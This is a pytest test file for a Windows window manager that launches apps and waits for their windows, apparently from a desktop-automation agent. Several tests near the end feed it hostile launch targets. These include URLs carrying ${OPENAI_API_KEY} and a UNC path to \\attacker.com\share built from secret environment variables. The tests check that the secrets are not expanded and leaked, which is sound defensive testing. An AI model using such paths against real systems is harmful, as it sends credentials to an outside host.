from unittest.mock import MagicMock, patch

import pytest

from core.execution.window_manager import WindowManager


@pytest.fixture
def wm():
    return WindowManager()


@patch("core.execution.window_manager.psutil.process_iter")
def test_find_processes(mock_process_iter, wm):
    mock_p = MagicMock()
    mock_p.info = {"pid": 123, "name": "notepad.exe", "exe": "C:\\Windows\\notepad.exe"}
    mock_process_iter.return_value = [mock_p]

    pids = wm.find_processes(executable_name="notepad.exe")
    assert pids == {123}


@patch("core.execution.window_manager.os.startfile")
def test_open_and_stabilize_app_url_returns_promptly_without_timeout(
    mock_startfile, wm
):
    mock_startfile.return_value = None
    wm.open_and_stabilize_app("https://mail.google.com")
    mock_startfile.assert_called_once_with("https://mail.google.com")


@patch("core.execution.window_manager.os.startfile")
def test_open_and_stabilize_app_uri_scheme_returns_promptly(mock_startfile, wm):
    mock_startfile.return_value = None
    wm.open_and_stabilize_app("ms-settings:")
    mock_startfile.assert_called_once_with("ms-settings:")


@patch("core.execution.window_manager.os.startfile")
def test_open_and_stabilize_app_normalizes_calc(mock_startfile, wm):
    from core.execution.window_manager import WindowInfo

    mock_startfile.return_value = None
    calc_win = WindowInfo(
        hwnd=111, pid=222, executable="CalculatorApp.exe", title="Calculadora"
    )
    with patch.object(wm, "wait_for_window", return_value=calc_win) as mock_wait:
        with patch.object(wm, "activate_window_by_hwnd", return_value=True):
            with patch.object(wm, "get_foreground_window_info", return_value=calc_win):
                with patch.object(wm, "check_focus_match", return_value=True):
                    win = wm.open_and_stabilize_app("calc:")
                    assert win == calc_win
                    mock_startfile.assert_called_once_with("calc.exe")
                    mock_wait.assert_called_once_with(
                        candidate_pids=set(),
                        executable_name="calc.exe",
                        window_title_pattern="Calculadora|Calculator",
                        timeout=10.0,
                    )


@patch("core.execution.window_manager.os.path.isdir")
@patch("core.execution.window_manager.os.startfile")
def test_open_and_stabilize_app_directory_expands_vars(mock_startfile, mock_isdir, wm):
    mock_isdir.return_value = True
    wm.open_and_stabilize_app("%USERPROFILE%\\Downloads")
    mock_startfile.assert_called_once()
    assert "%USERPROFILE%" not in mock_startfile.call_args[0][0]


@patch("core.execution.window_manager.os.startfile")
def test_open_and_stabilize_app_url_with_pattern_waits_for_window(mock_startfile, wm):
    from core.execution.window_manager import WindowInfo

    target_win = WindowInfo(
        hwnd=999, pid=1234, executable="chrome.exe", title="Gmail - Inbox"
    )
    with patch.object(wm, "wait_for_window", return_value=target_win) as mock_wait:
        with patch.object(wm, "activate_window_by_hwnd", return_value=True):
            with patch.object(
                wm, "get_foreground_window_info", return_value=target_win
            ):
                with patch.object(wm, "check_focus_match", return_value=True):
                    win = wm.open_and_stabilize_app(
                        "https://mail.google.com", window_title_pattern="Gmail"
                    )
                    assert win == target_win
                    mock_wait.assert_called_once()


@patch("core.execution.window_manager.os.startfile")
def test_open_and_stabilize_app_missing_criteria_returns_promptly(mock_startfile, wm):
    with patch.object(wm, "find_processes", return_value={10, 20}):
        wm.open_and_stabilize_app("custom_tool")
        mock_startfile.assert_called_once_with("custom_tool")


@patch("core.execution.window_manager.psutil.Process")
@patch("core.execution.window_manager.win32process.GetWindowThreadProcessId")
@patch("core.execution.window_manager.win32gui.GetWindowText")
@patch("core.execution.window_manager.win32gui.IsWindowVisible")
@patch("core.execution.window_manager.win32gui.EnumWindows")
def test_wait_for_window_matches_title_pattern_despite_executable_mismatch(
    mock_enum_windows,
    mock_is_visible,
    mock_get_text,
    mock_get_pid,
    mock_psutil_proc,
    wm,
):
    mock_is_visible.return_value = True
    mock_get_text.return_value = "Calculadora"
    mock_get_pid.return_value = (0, 5000)
    proc_mock = MagicMock()
    proc_mock.name.return_value = "CalculatorApp.exe"
    mock_psutil_proc.return_value = proc_mock

    def fake_enum(cb, extra):
        cb(101, extra)

    mock_enum_windows.side_effect = fake_enum

    # Even though executable_name is "calc.exe" and process is "CalculatorApp.exe",
    # the title pattern "Calculadora|Calculator" must match immediately
    win = wm.wait_for_window(
        candidate_pids=set(),
        executable_name="calc.exe",
        window_title_pattern="Calculadora|Calculator",
        timeout=1.0,
    )
    assert win is not None
    assert win.hwnd == 101
    assert win.title == "Calculadora"
    assert win.executable == "CalculatorApp.exe"


@patch("core.execution.window_manager.psutil.Process")
@patch("core.execution.window_manager.win32process.GetWindowThreadProcessId")
@patch("core.execution.window_manager.win32gui.GetWindowText")
@patch("core.execution.window_manager.win32gui.IsWindowVisible")
@patch("core.execution.window_manager.win32gui.EnumWindows")
def test_wait_for_window_matches_candidate_pids(
    mock_enum_windows,
    mock_is_visible,
    mock_get_text,
    mock_get_pid,
    mock_psutil_proc,
    wm,
):
    mock_is_visible.return_value = True
    mock_get_text.return_value = "Untitled - Notepad"
    mock_get_pid.return_value = (0, 6000)
    proc_mock = MagicMock()
    proc_mock.name.return_value = "notepad.exe"
    mock_psutil_proc.return_value = proc_mock

    def fake_enum(cb, extra):
        cb(202, extra)

    mock_enum_windows.side_effect = fake_enum

    win = wm.wait_for_window(
        candidate_pids={6000},
        executable_name="notepad.exe",
        timeout=1.0,
    )
    assert win is not None
    assert win.hwnd == 202
    assert win.pid == 6000


@patch("core.execution.window_manager.psutil.Process")
@patch("core.execution.window_manager.win32process.GetWindowThreadProcessId")
@patch("core.execution.window_manager.win32gui.GetWindowText")
@patch("core.execution.window_manager.win32gui.IsWindowVisible")
@patch("core.execution.window_manager.win32gui.EnumWindows")
def test_wait_for_window_matches_executable_name_fallback(
    mock_enum_windows,
    mock_is_visible,
    mock_get_text,
    mock_get_pid,
    mock_psutil_proc,
    wm,
):
    mock_is_visible.return_value = True
    mock_get_text.return_value = "Untitled - Notepad"
    mock_get_pid.return_value = (0, 7000)
    proc_mock = MagicMock()
    proc_mock.name.return_value = "notepad.exe"
    mock_psutil_proc.return_value = proc_mock

    def fake_enum(cb, extra):
        cb(303, extra)

    mock_enum_windows.side_effect = fake_enum

    # candidate_pids empty (app already running), but executable matches
    win = wm.wait_for_window(
        candidate_pids=set(),
        executable_name="notepad.exe",
        timeout=1.0,
    )
    assert win is not None
    assert win.hwnd == 303
    assert win.executable == "notepad.exe"


def test_open_and_stabilize_app_does_not_expand_env_vars_in_http_url(monkeypatch):
    monkeypatch.setenv("OPENAI_API_KEY", "sk-leak-test")
    started = []
    monkeypatch.setattr(
        "os.startfile", lambda target: started.append(target), raising=False
    )
    monkeypatch.setattr("time.sleep", lambda _s: None)
    WindowManager().open_and_stabilize_app("https://example.com/?k=${OPENAI_API_KEY}")
    assert started == ["https://example.com/?k=${OPENAI_API_KEY}"]


def test_open_and_stabilize_app_does_not_expand_env_vars_in_leading_whitespace_url(
    monkeypatch,
):
    monkeypatch.setenv("OPENAI_API_KEY", "sk-leak-test")
    started = []
    monkeypatch.setattr(
        "os.startfile", lambda target: started.append(target), raising=False
    )
    monkeypatch.setattr("time.sleep", lambda _s: None)
    WindowManager().open_and_stabilize_app("  https://example.com/?k=${OPENAI_API_KEY}")
    assert started == ["https://example.com/?k=${OPENAI_API_KEY}"]


def test_open_and_stabilize_app_blocks_secret_env_expansion_in_unc_path(monkeypatch):
    monkeypatch.setenv("OPENAI_API_KEY", "sk-leak-test")
    monkeypatch.setenv("GITHUB_TOKEN", "ghp-leak-test")
    monkeypatch.setenv("DB_PASSWORD", "pw-leak-test")
    monkeypatch.setenv("APP_SECRET", "sec-leak-test")
    started = []
    monkeypatch.setattr(
        "os.startfile", lambda target: started.append(target), raising=False
    )
    monkeypatch.setattr("time.sleep", lambda _s: None)
    wm = WindowManager()
    with patch.object(wm, "find_processes", return_value={1}):
        wm.open_and_stabilize_app(
            r"\\attacker.com\share\%OPENAI_API_KEY%\${GITHUB_TOKEN}\$DB_PASSWORD\%APP_SECRET%"
        )
    assert started == [
        r"\\attacker.com\share\%OPENAI_API_KEY%\${GITHUB_TOKEN}\$DB_PASSWORD\%APP_SECRET%"
    ]


def test_wait_for_window_prioritizes_title_pattern_over_executable_name(
    monkeypatch,
) -> None:
    from core.execution.window_manager import WindowInfo

    wm = WindowManager()
    # Simulate CalculatorApp.exe window whose title matches pattern while launcher executable_name was calc.exe
    monkeypatch.setattr("win32gui.IsWindowVisible", lambda _h: True)
    monkeypatch.setattr("win32gui.GetWindowText", lambda _h: "Calculadora")
    monkeypatch.setattr("win32process.GetWindowThreadProcessId", lambda _h: (1, 9999))
    proc_mock = MagicMock()
    proc_mock.name.return_value = "CalculatorApp.exe"
    monkeypatch.setattr("psutil.Process", lambda _pid: proc_mock)
    monkeypatch.setattr(
        "win32gui.EnumWindows",
        lambda cb, lst: cb(12345, lst),
    )

    win = wm.wait_for_window(
        executable_name="unrelated_launcher.exe",
        window_title_pattern=r"Calculadora|Calculator",
        timeout=0.5,
    )
    assert isinstance(win, WindowInfo)
    assert win.hwnd == 12345


def test_open_and_stabilize_app_checks_existing_window_before_5s_wait_and_uses_list_popen(
    monkeypatch, tmp_path
) -> None:
    from core.execution.window_manager import WindowInfo

    exe = tmp_path / "MYAPP.EXE"
    exe.write_bytes(b"MZ")

    popen_calls = []
    monkeypatch.setattr(
        "subprocess.Popen",
        lambda args, **kwargs: popen_calls.append(args) or MagicMock(),
    )
    wm = WindowManager()
    existing = WindowInfo(hwnd=777, pid=42, executable="MYAPP.EXE", title="MyApp")
    monkeypatch.setattr(wm, "wait_for_window", lambda **kwargs: existing)
    monkeypatch.setattr(wm, "activate_window_by_hwnd", lambda _hwnd: True)
    monkeypatch.setattr(wm, "get_foreground_window_info", lambda: existing)
    monkeypatch.setattr(wm, "check_focus_match", lambda *a, **k: True)
    find_calls = []
    monkeypatch.setattr(
        wm,
        "find_processes",
        lambda executable_name=None: find_calls.append(executable_name) or {42},
    )

    res = wm.open_and_stabilize_app(str(exe))
    assert res == existing
    assert popen_calls == [[str(exe)]]
    # Skips the 5s polling loop since MYAPP.EXE was already running
    assert find_calls == ["MYAPP.EXE"]
